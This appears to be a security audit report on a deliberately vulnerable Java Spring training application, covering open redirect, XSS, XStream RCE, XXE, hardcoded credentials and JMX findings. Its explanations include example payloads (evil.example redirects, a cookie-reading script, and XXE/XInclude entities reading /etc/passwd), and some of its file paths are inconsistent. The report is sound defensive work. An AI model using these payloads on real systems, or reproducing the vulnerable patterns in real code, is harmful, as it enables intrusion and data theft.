### [HIGH] Open redirect via unvalidated `url` parameter (Spring `redirect:` view)
- **File**: `src/main/java/org/oychou/controller/URLRedirect.java:32`
- **CWE**: CWE-601
- **Evidence**:
```java
    @GetMapping("/redirect")
    public String redirect(@RequestParam("url") String url) {
        return "redirect:" + url;
    }
```
- **Explanation**: The user-supplied `url` is concatenated directly into the `redirect:` view name, so Spring issues a `302` to any absolute URL. An attacker can craft a link such as `http://localhost:8080/urlRedirect/redirect?url=https://evil.example/phish` and distribute it; victims trusting the trusted domain are silently redirected to an attacker-controlled site, enabling phishing and credential theft. No whitelist/relative-path validation is applied (unlike the `sendRedirect/sec` handler).

### [HIGH] Open redirect via `Location` response header injection
- **File**: `src/main/java/org/oychou/controller/URLRedirect.java:42`
- **CWE**: CWE-601
- **Evidence**:
```java
    public static void setHeader(HttpServletRequest request, HttpServletResponse response) {
        String url = request.getParameter("url");
        response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
        response.setHeader("Location", url);
    }
```
- **Explanation**: The `url` request parameter is written verbatim into the `Location` header of a `301` response with no validation. `http://host/urlRedirect/setHeader?url=https://evil.example` produces a permanent redirect to an arbitrary external site. Because it is a 301, browsers cache it aggressively, making the phishing impact persistent. Additionally, if `url` is absent, `setHeader` is called with `null`, causing an NPE/500 (minor DoS).

### [HIGH] Open redirect via `HttpServletResponse.sendRedirect`
- **File**: `src/main/java/org/oychou/controller/URLRedirect.java:54`
- **CWE**: CWE-601
- **Evidence**:
```java
    public static void sendRedirect(HttpServletRequest request, HttpServletResponse response) throws IOException {
        String url = request.getParameter("url");
        response.sendRedirect(url); // 302 redirect
    }
```
- **Explanation**: `sendRedirect` is called with the raw request parameter, allowing redirection to any external URL (`http://host/urlRedirect/sendRedirect?url=https://evil.example`). This is the classic open redirect used for phishing and for bypassing URL-based security filters/allow-lists on downstream links. The safe variant exists at `/sendRedirect/sec` but this endpoint remains publicly reachable.

### [MEDIUM] Unvalidated `RequestDispatcher.forward` to arbitrary internal path
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:66`
- **CWE**: CWE-22
- **Evidence**:
```java
    public static void forward(HttpServletRequest request, HttpServletResponse response) {
        String url = request.getParameter("url");
        RequestDispatcher rd = request.getRequestDispatcher(url);
        try {
            rd.forward(request, response);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
```
- **Explanation**: Although the comment claims this is safe, the `url` parameter is fully attacker-controlled and passed to `getRequestDispatcher`. Values such as `/WEB-INF/web.xml`, `/WEB-INF/classes/...`, or other internal admin endpoints can be forwarded to, exposing server-side resources or invoking internal controllers that are not intended to be reachable directly (the forward executes with the request's own authentication context). The exception is also swallowed and only printed, hiding abuse.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unescaped request parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```java
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The user-supplied `xss` parameter is echoed back into the response body with no output encoding or sanitization. A request such as `/xss/reflect?xss=<script>alert(document.cookie)</script>` returns the payload verbatim. Whenever the response is rendered as HTML (content negotiation to `text/html`, a misconfigured `StringHttpMessageConverter`/`produces` mapping, or the value being embedded by a downstream view), the script executes in the victim's browser, enabling session/cookie theft and arbitrary actions in the user's context. The controller's own Javadoc documents this as vulnerable code, confirming the intent.

### [HIGH] Stored XSS via unencoded cookie value
- **File**: `src/main/java/org/joychou/controller/XSS.java:42`
- **CWE**: CWE-79
- **Evidence**:
```java
@RequestMapping("/stored/store")
@ResponseBody
public String store(String xss, HttpServletResponse response) {
    Cookie cookie = new Cookie("xss", xss);
    response.addCookie(cookie);
    return "Set param into cookie";
}
```
- **Explanation**: The attacker-controlled `xss` parameter is stored in a cookie without any validation or encoding, and the cookie is then read back and returned unescaped by `show()` (line 57-58), which is the classic stored-XSS sink. The payload persists in the browser cookie jar and is re-served on every subsequent request to `/xss/stored/show`, so the malicious script executes repeatedly for the victim. Additionally, the cookie is created without `HttpOnly`/`Secure` flags, so the injected script can read the cookie value directly via `document.cookie`.

### [MEDIUM] Cookie created without HttpOnly/Secure flags
- **File**: `src/main/java/org/joychou/controller/XSS.java:43`
- **CWE**: CWE-1004
- **Evidence**:
```java
Cookie cookie = new Cookie("xss", xss);
response.addCookie(cookie);
```
- **Explanation**: The cookie is set without `cookie.setHttpOnly(true)` or `cookie.setSecure(true)`. It is therefore readable by JavaScript (`document.cookie`) and transmittable over plain HTTP, allowing any XSS on the origin (including the reflected/stored XSS above) or a network attacker to steal the value.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Unsafe XStream deserialization of untrusted XML enables Remote Code Execution
- **File**: `src/main/java/org/oychou/controller/XStreamRce.java:26-29`
- **CWE**: CWE-502 (Deserialization of Untrusted Data) / CWE-917
- **Evidence**:
```java
String xml = WebUtils.getRequestBody(request);
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The controller reads the raw HTTP request body and deserializes it with XStream after explicitly granting `AnyTypePermission.ANY`, which disables XStream's type allow-list security framework entirely. Any anonymous remote client can POST a crafted XML payload (e.g. a `java.lang.ProcessBuilder`/`javax.script.ScriptEngineManager`/`java.lang.Runtime` gadget chain, or a `dynamic-proxy`/`EventHandler` chain) to `/xstream` and trigger arbitrary code execution on the server under the application's OS account. The `DomDriver` also permits standard XML entity constructs, so XXE-based file disclosure/SSRF is possible depending on the parser configuration. The comment claiming "update xstream to 1.4.11" is not a mitigation: `AnyTypePermission.ANY` re-enables the pre-1.4.8 behavior, and even 1.4.11+ still permits a large set of dangerous types. The endpoint must either be removed or restricted to a strict type allow-list (e.g. `xstream.allowTypesByWildcard(new String[]{"org.joychou.dao.**"})`) with `XStream.setupDefaultSecurity(xstream)` applied first, plus authentication/authorization on the route.

## src/main/java/org/joychou/controller/XXE.java

### [CRITICAL] XML External Entity (XXE) injection in XMLReader parsing
- **File**: `src/main/java/org/joychou/controller/XXE.java:53`
- **CWE**: CWE-611
- **Evidence**:
```java
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The parser is created with default settings, so DTDs and external entities are enabled. An attacker posting a body such as `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>` causes the server to resolve the external entity, allowing local file disclosure and SSRF (e.g. `http://internal-host/`), and potentially denial of service via recursive entity expansion (Billion Laughs).

### [CRITICAL] XXE in SAXBuilder parsing
- **File**: `src/main/java/org/joychou/controller/XXE.java:92`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXBuilder builder = new SAXBuilder();
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: JDOM2 SAXBuilder with default features resolves external entities and DTDs. Attacker-controlled XML with an external entity declaration results in arbitrary local file read / SSRF from the server.

### [CRITICAL] XXE in dom4j SAXReader parsing
- **File**: `src/main/java/org/joychou/controller/XXE.java:129`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXReader reader = new SAXReader();
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: dom4j SAXReader without disabling external entities/DTD parses attacker-supplied entity declarations, enabling file disclosure, SSRF and entity-expansion DoS.

### [CRITICAL] XXE in SAXParser parsing
- **File**: `src/main/java/org/joychou/controller/XXE.java:166`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: Default JAXP SAXParserFactory allows DOCTYPE and external entities. Attacker-supplied XML with external entity references causes the server to fetch arbitrary URLs or read local files.

### [CRITICAL] XXE in Apache Commons Digester parsing
- **File**: `src/main/java/org/joychou/controller/XXE.java:204`
- **CWE**: CWE-611
- **Evidence**:
```java
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Digester3 with default rules resolves external entities, so a malicious DOCTYPE/ENTITY payload yields local file read or SSRF.

### [CRITICAL] XXE in DocumentBuilder parsing
- **File**: `src/main/java/org/joychou/controller/XXE.java:239`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
```
- **Explanation**: Default DocumentBuilderFactory is vulnerable to XXE; the parsed content is even echoed back in the HTTP response, turning this into a direct file-read oracle (e.g. reading /etc/passwd or application config files).

### [CRITICAL] XXE in XMLReader obtained from SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:348`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: Same as the SAXParser case — no entity/DTD hardening, so attacker-controlled XML triggers external entity resolution (file disclosure/SSRF).

### [HIGH] XInclude-based XXE in DocumentBuilder XInclude endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:317`
- **CWE**: CWE-611
- **Evidence**:
```java
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
...
Document document = db.parse(is);
```
- **Explanation**: Disabling DOCTYPE does not prevent XInclude processing. With `setXIncludeAware(true)`, an attacker can submit `<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="file:///etc/passwd" parse="text"/></foo>` and the included file content is injected into the document (and logged), yielding local file disclosure / SSRF. The "sec" variant is therefore still exploitable.

### [HIGH] XXE in dom4j DocumentHelper.parseText
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText` uses a default SAXReader; on dom4j versions below 2.1.1 external entities are enabled, so attacker-supplied XML with an ENTITY declaration results in file disclosure/SSRF.

### [LOW] Internal exception details returned to client
- **File**: `src/main/java/org/joychou/controller/XXE.java:259`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
    e.printStackTrace();
    logger.error(e.toString());
    return e.toString();
}
```
- **Explanation**: Returning raw exception messages/stack details to the HTTP client leaks internal implementation information (parser versions, file paths, class names) that helps an attacker refine XXE payloads.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) injection via Apache POI OOXML parsing of untrusted upload
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
@ResponseBody
public String ooxml_xxe(MultipartFile file) throws IOException {
    XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The uploaded file's bytes are handed directly to `XSSFWorkbook`, which internally parses the OOXML package parts (e.g. `xl/sharedStrings.xml`, `xl/workbook.xml`) with a non-hardened XML parser. An attacker can upload a crafted `.xlsx` whose XML parts contain a DOCTYPE with an external entity, e.g. `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` and `&xxe;` in a shared string. The parser resolves the entity, and the resolved content is read back into the cell value and echoed in the HTTP response (`sbResult.append(cell.getStringCellValue())`), yielding local file disclosure (and SSRF to internal hosts via `http://`/`https://` entity URIs). The code's own comment confirms the vulnerable dependency range (Apache POI/poi-ooxml ≤ 3.14; fixed in 3.15+), and no `SAXParserFactory` hardening, `setFeature` disabling DTDs, or `ZipSecureFile`/entity-expansion limits are applied. Impact: arbitrary file read from the server, SSRF, and denial of service via entity expansion (billion laughs). Fix: upgrade poi-ooxml to ≥ 3.15 (ideally ≥ 5.x) and/or parse with a hardened XML parser that disables DTDs and external entities.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XXE via untrusted XLSX upload parsed by vulnerable xlsx-streamer
- **File**: `src/main/java/org/oychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
    @PostMapping("/readxlsx")
    public void xllx_streamer_xxe(MultipartFile file) throws IOException {
        StreamingReader.builder().open(file.getInputStream());
    }
```
- **Explanation**: The uploaded file's raw bytes are handed directly to `StreamingReader` (monitorjbl xlsx-streamer). In versions prior to 2.1.0 the underlying SAX/DOM XML parsing of the XLSX package parts does not disable DTD processing and external entity resolution, so an attacker can upload a crafted `.xlsx` (a ZIP containing a `xl/workbook.xml` or other part with an external entity) that references `file:///etc/passwd` or an internal HTTP URL. When the parser resolves the entity, the contents are disclosed (or an outbound SSRF request is made), leading to local file disclosure, SSRF, and potentially denial of service via entity expansion (billion laughs). The fix is to upgrade xlsx-streamer to 2.1.0+ (as noted in the file header) or to pre-parse with a hardened XML parser that disables DTDs/external entities. The same flaw is reproduced in the `main` method at line 41.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded in-memory user credentials with plaintext password storage
- **File**: `src/main/java/org/oychou/security/WebSecurityConfig.java:110-115`
- **CWE**: CWE-798
- **Evidence**:
```java
    @Autowired
    public void configureGlobal(AuthenticationManagerBuilder auth) throws Exception {
        auth
                .inMemoryAuthentication()
                .withUser("joychou").password("joychou123").roles("USER").and()
                .withUser("admin").password("admin123").roles("USER", "ADMIN");
    }
```
- **Explanation**: The security configuration ships with two fixed accounts (`joychou/joychou123`, `admin/admin123`) defined directly in source code. No `PasswordEncoder` is registered, so Spring Security falls back to `NoOpPasswordEncoder` and compares the submitted password in cleartext. Anyone with read access to the repository, a leaked artifact, or simply guessing these trivial defaults can authenticate as the `admin` user (which holds the `ADMIN` role) and reach every endpoint protected by `anyRequest().authenticated()`. Credentials should come from a secret store/environment and be hashed with a strong `PasswordEncoder` (e.g. `BCryptPasswordEncoder`).

## src/main/resources/logback-online.xml

### [LOW] JMX configurator exposes mutable logging configuration
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-284
- **Evidence**:
```
    11      <jmxConfigurator/>
```
- **Explanation**: `<jmxConfigurator/>` registers the Logback `ch.qos.logback.classic.jmx.JMXConfigurator` MBean, which allows the log level, appender definitions, and log file destinations to be changed at runtime by any principal able to reach the JVM's JMX server. If the application is launched with JMX remote access enabled (e.g. `-Dcom.sun.management.jmxremote.port=9010` without authentication/SSL, common in container and cloud deployments), an unauthenticated network attacker can connect and reconfigure logging — e.g. raise the root level to suppress audit trails, or repoint appenders to exfiltrate or overwrite arbitrary files — thereby blinding monitoring and defeating incident response. The MBean should be removed or the JMX endpoint restricted to authenticated, TLS-protected local access.
